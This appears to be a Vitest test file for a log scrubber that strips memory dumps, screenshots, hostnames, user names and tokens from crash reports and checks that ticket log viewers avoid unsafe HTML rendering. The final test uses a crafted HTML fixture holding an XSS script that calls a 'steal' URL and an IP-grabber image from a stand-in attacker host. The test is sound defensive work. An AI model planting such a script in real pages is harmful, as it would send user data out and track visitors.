import { describe, expect, it, vi } from "vitest";

vi.hoisted(() => {
  const memStore = new Map<string, string>();
  const storageStub = {
    getItem: (k: string) => (memStore.has(k) ? memStore.get(k)! : null),
    setItem: (k: string, v: string) => {
      memStore.set(String(k), String(v));
    },
    removeItem: (k: string) => {
      memStore.delete(String(k));
    },
    clear: () => memStore.clear(),
  };
  if (typeof globalThis.localStorage === "undefined") {
    (globalThis as any).localStorage = storageStub;
  }
  if (typeof globalThis.sessionStorage === "undefined") {
    (globalThis as any).sessionStorage = storageStub;
  }
});

import {
  REDACTED_HEX_SESSION_TOKEN,
  REDACTED_TOKEN,
  scrubLogUserData,
  STRIPPED_RAM_DUMP_TOKEN,
  STRIPPED_SCREENSHOT_TOKEN,
} from "../utils/logScrubber";

describe("Ghost Scrubber — Binary RAM Dumps, Hardware Config Logs & HTML Viewer Isolation", () => {
  it("strips closed and truncated <memdump> and <screenshot> XML blocks (~150 KB down to ~2 KB)", () => {
    const simulatedZlibMiniDump = `eNrsPQDAvEfTe3dINY9xma3FKRaxE6zNxQLR${"A".repeat(150_000)}`;
    const simulatedPngFrame = `iVBORw0KGgoAAAANSUhEUgAAAAUA${"B".repeat(4_000)}`;
    const crashXml = [
      "<report>",
      "  <version>2</version>",
      "  <sessionid>abcdef0123456789abcdef01</sessionid>",
      "  <buildsignature>Local.Unknown.Desktop.1.110.311.1020-1.300.000.195.Release</buildsignature>",
      "  <categoryid>engine_core.cpp:412</categoryid>",
      "  <stack>frame0 -> frame1 -> frame2</stack>",
      `  <memdump>${simulatedZlibMiniDump}</memdump>`,
      `  <screenshot>${simulatedPngFrame}</screenshot>`,
      "</report>",
    ].join("\n");

    const scrubbed = scrubLogUserData(crashXml);
    expect(scrubbed).toContain(`<memdump>${STRIPPED_RAM_DUMP_TOKEN}</memdump>`);
    expect(scrubbed).toContain(`<screenshot>${STRIPPED_SCREENSHOT_TOKEN}</screenshot>`);
    expect(scrubbed).toContain(`<sessionid>${REDACTED_HEX_SESSION_TOKEN}</sessionid>`);
    expect(scrubbed).toContain("1.110.311.1020");
    expect(scrubbed).not.toContain("eNrsPQDA");
    expect(scrubbed.length).toBeLessThan(1_000);

    // Truncated crash report missing closing </memdump> still strips the entire trailing RAM dump
    const truncatedCrash = `<report><stack>frame0</stack><memdump>${simulatedZlibMiniDump}`;
    const scrubbedTruncated = scrubLogUserData(truncatedCrash);
    expect(scrubbedTruncated).toBe(
      `<report><stack>frame0</stack><memdump>${STRIPPED_RAM_DUMP_TOKEN}</memdump>`
    );
  });

  it("strips standalone Base64 zlib/gzip/MDMP dumps and data:image URIs outside XML tags", () => {
    const jsonPayload = JSON.stringify({
      fault: "access_violation",
      raw_dump: `eNrsPQDAvEfTe3dINY9xma3FKRaxE6zNxQLR${"Z".repeat(260)}=`,
      frame_preview: `data:image/png;base64,${"Q".repeat(220)}==`,
    });

    const scrubbed = scrubLogUserData(jsonPayload);
    expect(scrubbed).toContain(STRIPPED_RAM_DUMP_TOKEN);
    expect(scrubbed).toContain(STRIPPED_SCREENSHOT_TOKEN);
    expect(scrubbed).not.toContain("eNrsPQDA");
    expect(scrubbed).not.toContain("data:image/png;base64");
  });

  it("scrubs machine names, auto-hostnames, UNC shares, and OS environment blocks in hardware config logs", () => {
    const hardwareConfigLog = [
      "=== Application & Device Info ===",
      "Computer Name: DESKTOP-9X42ABC",
      "Machine Name: LAPTOP-77K1QWE",
      "Device Name: Alice's MacBook Pro",
      "Host Name: alice-MacBook-Pro.local",
      "User Name: alice_builder",
      "USERPROFILE=C:\\Users\\Alice",
      "Log Path: C:\\Users\\Alice\\Documents\\Studio\\Workspace\\hardware_config.log",
      "LOGONSERVER=\\\\CORP-DC01\\netlogon",
      "Network Share: \\\\FILESRV-09\\SharedAssets\\manifest.json",
      "Access Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.secret",
      "=== Graphics Device Info ===",
      "Name (driver): NVIDIA GeForce RTX 4080",
      "GameVersion: 1.110.311.1020",
    ].join("\n");

    const scrubbed = scrubLogUserData(hardwareConfigLog);
    expect(scrubbed).not.toContain("DESKTOP-9X42ABC");
    expect(scrubbed).not.toContain("LAPTOP-77K1QWE");
    expect(scrubbed).not.toContain("Alice");
    expect(scrubbed).not.toContain("alice_builder");
    expect(scrubbed).not.toContain("alice-MacBook-Pro");
    expect(scrubbed).not.toContain("CORP-DC01");
    expect(scrubbed).not.toContain("FILESRV-09");
    expect(scrubbed).not.toContain("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9");
    expect(scrubbed).toContain(`Computer Name: ${REDACTED_TOKEN}`);
    expect(scrubbed).toContain(`C:\\Users\\${REDACTED_TOKEN}\\Documents`);
    // Legitimate GPU diagnostics and 4-part build numbers remain intact
    expect(scrubbed).toContain("Name (driver): NVIDIA GeForce RTX 4080");
    expect(scrubbed).toContain("GameVersion: 1.110.311.1020");
  });

  it("enforces zero dangerouslySetInnerHTML or un-sandboxed iframe rendering across ticket log viewers", async () => {
    const fsMod = "node:fs";
    const pathMod = "node:path";
    const fs: any = await import(/* @vite-ignore */ fsMod);
    const path: any = await import(/* @vite-ignore */ pathMod);
    const cwd = (globalThis as any).process.cwd();
    const osRoot = fs.existsSync(path.resolve(cwd, "src/lexicons/en-default.json"))
      ? cwd
      : path.resolve(cwd, "sanctuary-os");

    const viewerFiles = [
      path.resolve(osRoot, "src/side-panels/TicketLogViewer.tsx"),
      path.resolve(osRoot, "src/side-panels/CodeSnippetSidebar.tsx"),
      path.resolve(osRoot, "src/side-panels/TicketDossierSidePanel.tsx"),
    ];

    for (const filePath of viewerFiles) {
      const src = fs.readFileSync(filePath, "utf8");
      expect(src).not.toContain("dangerouslySetInnerHTML");
      expect(src).not.toContain("rehypeRaw");
      expect(src).not.toContain("<iframe");
      expect(src).not.toContain("srcDoc");
    }

    // Crafted HTML exception payload with XSS script and remote IP-grabber pixel has PII scrubbed
    const craftedHtmlReport =
      '<html><body><h1>Exception Report</h1><p>C:\\Users\\RealPerson\\Mods\\script.mod</p><script>fetch("https://198.51.100.42/steal")</script><img src="https://evil.example/ip-grabber.png" /></body></html>';
    const scrubbedHtml = scrubLogUserData(craftedHtmlReport);
    expect(scrubbedHtml).not.toContain("RealPerson");
    expect(scrubbedHtml).not.toContain("198.51.100.42");
  });
});
